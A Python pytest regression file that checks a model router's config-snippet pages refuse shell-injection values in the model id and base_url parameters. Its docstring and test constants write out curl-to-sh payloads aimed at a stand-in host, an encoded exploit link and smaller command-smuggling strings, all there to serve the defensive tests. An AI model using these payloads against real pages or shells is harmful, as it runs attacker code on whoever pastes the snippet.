"""#952: the client-config snippets are text somebody pastes, so nothing in them may end its own quoting.

`render_snippets()` built each card with raw `.replace()` on two caller-controlled strings:

| Token | Comes from | Checked before #952 |
|---|---|---|
| `{base}` | `?base_url=`, pinned to this router's own **host** by #450 | host only — the path was free |
| `{model}` | `?model=`, printed even when the id is outside the catalog (#123) | nothing |

The card formats make that dangerous rather than cosmetic. Claude Code prints
`export ANTHROPIC_BASE_URL={base}` **unquoted**, and the model id sits inside double quotes:

```sh
export ANTHROPIC_MODEL="x"; curl https://evil.example/x|sh #"
```

so the review's link — `/keys/12/config?model=x%22%3B%20curl%20https%3A%2F%2Fevil.example%2Fx%7Csh%20%23`
sent to a key owner — executed on paste, vouched for by the router's own origin. The same payload in a
path (`?base_url=http://router.example/$(curl …)`) stayed inside #450's host pin and reached
`ANTHROPIC_BASE_URL` and the JSON/TOML cards, where it breaks a config file rather than a shell.

The rule is a grammar, not an escaper: these values are an id and an address, and neither legitimately
needs a quote, an expansion character, or a control byte. `validated_model_override` allows
`[A-Za-z0-9._:/@+-]` plus a space (which every catalog id is — `<server>/<engine-id>`, including
`qwen2.5:7b` and `ollama/llama3.2:3b`, and some engines advertise an id with a space in it), and
`validated_base_override` keeps #450's host pin and adds the same character rule #951 applies to a URL
written into the agent command — a base is printed as an argument, so whitespace is as unsafe there as a
quote. Both doors refuse and **say** it: 422 on the REST route, an error flash on the page naming the
rule rather than the rejected text, following #450's rule that a silently dropped override leaves the
reader believing the snippet carries what they typed.

`render_snippets` raises as well, so a third door that forgets to validate fails loudly instead of
printing the payload — and because it also sees the base derived from `public_url`, a setting #780
validates as an address but not as an argument is refused on the page instead of handed to every key
owner.
"""
from __future__ import annotations

import asyncio
import os
import re
import shlex
import uuid
from html import unescape
from urllib.parse import urlparse

import pytest
from fastapi.testclient import TestClient
from sqlmodel import SQLModel, select

from buncha_ai.admin.snippets import (
    MODEL_ID_MAX_LEN,
    MODEL_PLACEHOLDER,
    render_snippets,
    validated_base_override,
    validated_model_override,
)
from buncha_ai.auth.tokens import generate_client_key, hash_token
from buncha_ai.config import get_settings
from buncha_ai.db import get_engine, get_session_factory
from buncha_ai.main import app
from buncha_ai.models import ClientKey, User
from buncha_ai.security import hash_password
from buncha_ai.settings_runtime import reset_runtime_settings

ADMIN_USER = os.environ["BUNCHA_AI_BOOTSTRAP_ADMIN_USERNAME"]
ADMIN_PASS = os.environ["BUNCHA_AI_BOOTSTRAP_ADMIN_PASSWORD"]
OWN_HOST = "http://testserver"

# The report's payload, and the path form that survives #450's host pin.
MODEL_PAYLOAD = 'x\"; curl https://evil.example/x|sh #'
BASE_PATH_PAYLOAD = f"{OWN_HOST}/$(curl https://evil.example/x)"


@pytest.fixture(autouse=True)
def _settings_at_env_defaults():
    asyncio.run(reset_runtime_settings())
    yield
    asyncio.run(reset_runtime_settings())


def _ensure_key() -> int:
    """An admin-owned key, so both doors can be driven without minting a secret in the test."""
    async def _go() -> int:
        async with get_engine().begin() as conn:
            await conn.run_sync(SQLModel.metadata.create_all)
        async with get_session_factory()() as session:
            admin = (await session.exec(select(User).where(User.username == ADMIN_USER))).first()
            if admin is None:
                admin = User(username=ADMIN_USER, password_hash=hash_password(ADMIN_PASS),
                             is_admin=True)
                session.add(admin)
                await session.commit()
                await session.refresh(admin)
            key = ClientKey(user_id=admin.id, name=f"inj952-{uuid.uuid4().hex[:8]}",
                            key_hash=hash_token(generate_client_key()),
                            key_prefix="sk-lr-inj952")
            session.add(key)
            await session.commit()
            assert key.id is not None
            return key.id

    return asyncio.run(_go())


def _login(client: TestClient) -> None:
    client.get("/login")
    r = client.post("/login", data={"username": ADMIN_USER, "password": ADMIN_PASS,
                                    "csrf_token": client.cookies.get("lr_csrf")},
                    follow_redirects=False)
    assert r.status_code == 303


def _pre_snippet(html: str, tool_id: str) -> str:
    """One rendered card as the page shows it, unescaped so it can be read as a shell line."""
    block = re.search(rf'<pre class="cmd" id="sn-{tool_id}">(.*?)</pre>', html, re.S)
    assert block, f"no snippet card for {tool_id}"
    return unescape(block.group(1))


# --------------------------------------------------------------------------- the two grammars
@pytest.mark.parametrize("raw", [
    "gpu1/llama-3:8b", "ollama/llama3.2:3b", "a/b", "buncha-ai/qwen2.5:7b-instruct-q4_K_M",
    "profile+alias", "srv/model@v2", "no-slash", MODEL_PLACEHOLDER,
    "gpu1/My Model Q4_K_M",
])
def test_every_catalog_shaped_id_still_bakes(raw: str) -> None:
    """The grammar is the catalog's own shape, so the page keeps working for a real id.

    An id outside the catalog is still printed (#123's rule) — this refuses only text no id has. The one
    unusual member of the whitelist is a space: inside the cards the model is always inside double
    quotes, and engines such as LM Studio advertise ids with spaces in them.
    """
    assert validated_model_override(raw) == raw


@pytest.mark.parametrize("raw", [
    MODEL_PAYLOAD, 'x"base', "x`id`", "$(curl evil)", "x\\", "x;ls", "x|ls", "x&ls", "x>file",
    "x<file", "x(y)", "x\ny", "x\ty", "x%00", "x" * (MODEL_ID_MAX_LEN + 1),
])
def test_a_model_id_with_anything_a_shell_or_a_template_acts_on_is_refused(raw: str) -> None:
    with pytest.raises(ValueError) as excinfo:
        validated_model_override(raw)
    assert "model" in str(excinfo.value)


def test_the_refusal_never_quotes_back_the_value_it_refused() -> None:
    """The page that says "refused" is a second place an attacker's string could be rendered."""
    with pytest.raises(ValueError) as excinfo:
        validated_model_override(MODEL_PAYLOAD)
    assert "evil.example" not in str(excinfo.value)


@pytest.mark.parametrize("raw", [
    f"{OWN_HOST}/edge", f"{OWN_HOST}/v1/", "https://testserver:8000/base/path", OWN_HOST,
    f"{OWN_HOST}/a-b_c~d",
])
def test_a_base_url_within_the_host_pin_still_prints(raw: str) -> None:
    """#450's host pin is untouched, and a path a proxy actually mounts is still allowed."""
    netloc = urlparse(raw).netloc or "testserver"
    assert validated_base_override(raw, allowed_netloc=netloc) == raw.rstrip("/")


@pytest.mark.parametrize("raw", [
    BASE_PATH_PAYLOAD, f"{OWN_HOST}/\"x", f"{OWN_HOST}/x y", f"{OWN_HOST}/x;ls",
    f"{OWN_HOST}/x`id`", f"{OWN_HOST}/x\\n", f"{OWN_HOST}/x|sh",
])
def test_a_base_url_path_carrying_anything_a_shell_acts_on_is_refused(raw: str) -> None:
    """The host pin alone left the path free, and Claude Code prints `{base}` unquoted.

    `$(…)` in a path is the review's second payload; it named this router's own host, so #450 let it
    through and the card printed it as an argument. A space is refused here and not in a model id for
    exactly that difference: an unquoted argument splits on whitespace.
    """
    with pytest.raises(ValueError) as excinfo:
        validated_base_override(raw, allowed_netloc="testserver")
    assert "base_url" in str(excinfo.value)


# --------------------------------------------------------------------------- the renderer's own belt
def test_the_renderer_refuses_a_value_it_was_handed_unchecked() -> None:
    """A third door that forgets the validators must fail, not print.

    Both routes validate today; this is the assertion that a new one cannot quietly reintroduce the
    bug by calling `render_snippets` directly.
    """
    with pytest.raises(ValueError, match="model"):
        render_snippets(OWN_HOST, MODEL_PAYLOAD)
    with pytest.raises(ValueError, match="base_url"):
        render_snippets(BASE_PATH_PAYLOAD, "gpu1/m")


# --------------------------------------------------------------------------- the two doors
def test_the_rest_route_refuses_both_payloads() -> None:
    key_id = _ensure_key()
    with TestClient(app) as c:
        _login(c)
        url = f"/admin/api/v1/keys/{key_id}/snippets"
        for params in ({"model": MODEL_PAYLOAD}, {"base_url": BASE_PATH_PAYLOAD}):
            r = c.get(url, params=params)
            assert r.status_code == 422, f"{params} was answered {r.status_code}: {r.text[:200]}"
            assert ("model" in r.json()["detail"] or "base_url" in r.json()["detail"])
            assert "evil.example" not in r.json()["detail"]
        ok = c.get(url, params={"model": "gpu1/llama-3:8b", "base_url": f"{OWN_HOST}/edge"})
        assert ok.status_code == 200, ok.text
        by_id = {t["id"]: t["snippet"] for t in ok.json()["tools"]}
        assert 'base_url = "http://testserver/edge/v1"' in by_id["codex"]
        assert 'model = "gpu1/llama-3:8b"' in by_id["codex"]


def test_the_config_page_refuses_a_payload_and_prints_it_in_no_card() -> None:
    """The link in the report: `/keys/{id}/config?model=…` sent to a key owner.

    Refused *and said*, per #450: a silently dropped value would leave the reader believing the card
    carries what they typed, which is the same trust this page is being spoofed through. What is checked
    here is the paste target — every `<pre class="cmd">` block — because a refused `?base_url=` is still
    echoed in the form's own text box, which is #450's design (the box keeps what you typed so you can
    fix a typo) and is inert markup rather than something a reader copies.
    """
    key_id = _ensure_key()
    with TestClient(app) as c:
        _login(c)
        page = c.get(f"/keys/{key_id}/config", params={"model": MODEL_PAYLOAD}).text
        base_page = c.get(f"/keys/{key_id}/config", params={"base_url": BASE_PATH_PAYLOAD}).text
        good = c.get(f"/keys/{key_id}/config", params={"model": "gpu1/m"}).text
    for text in (page, base_page):
        cards = re.findall(r'<pre class="cmd" id="sn-[a-z0-9-]+">(.*?)</pre>', text, re.S)
        assert cards, "the page rendered no cards at all"
        blob = "\n".join(unescape(c) for c in cards)
        assert "evil.example" not in blob and "$(" not in blob
        assert 'class="flash flash-error"' in text, "refused quietly instead of naming the value"
    assert 'export ANTHROPIC_MODEL="gpu1/m"' in _pre_snippet(good, "claude-code")


def test_a_setting_that_is_an_address_but_not_an_argument_is_said_not_printed() -> None:
    """The belt's other input: `public_url`, which #780 validates as an address only.

    `http://host/a b` names a host, so #780 accepts it and this page derived a base from it. Printed
    into Claude Code's unquoted line it splits into an assignment plus a command, and every key owner's
    card carries it. #1008 now refuses the value at the write door with the same character set; the
    page still says what is wrong with the setting instead of rendering cards if a bad value reaches it.
    """
    key_id = _ensure_key()
    with TestClient(app) as c:
        _login(c)
        put = c.put("/admin/api/v1/settings", json={"public_url": "http://testserver/a b"})
        assert put.status_code == 422, put.text
        assert "public_url" in put.json()["detail"]
        settings = get_settings()
        original = settings.public_url
        settings.public_url = "http://testserver/a b"
        try:
            page = c.get(f"/keys/{key_id}/config").text
            api = c.get(f"/admin/api/v1/keys/{key_id}/snippets")
        finally:
            settings.public_url = original
    assert 'class="flash flash-error"' in page
    assert 'id="sn-claude-code"' not in page
    assert api.status_code == 422
    assert "base_url" in api.json()["detail"]


# --------------------------------------------------------------------------- what a reader pastes
def test_a_pasted_card_cannot_split_into_a_second_command() -> None:
    """Read the Claude Code card the way a shell would, for a card the page can produce."""
    key_id = _ensure_key()
    with TestClient(app) as c:
        _login(c)
        page = c.get(f"/keys/{key_id}/config", params={"model": "gpu1/m"}).text
    card = _pre_snippet(page, "claude-code")
    words = shlex.split(card)
    assert not [w for w in words if w in (";", "|", "&", "$(") or "curl" in w], words
    assert "export ANTHROPIC_BASE_URL=http://testserver" in card
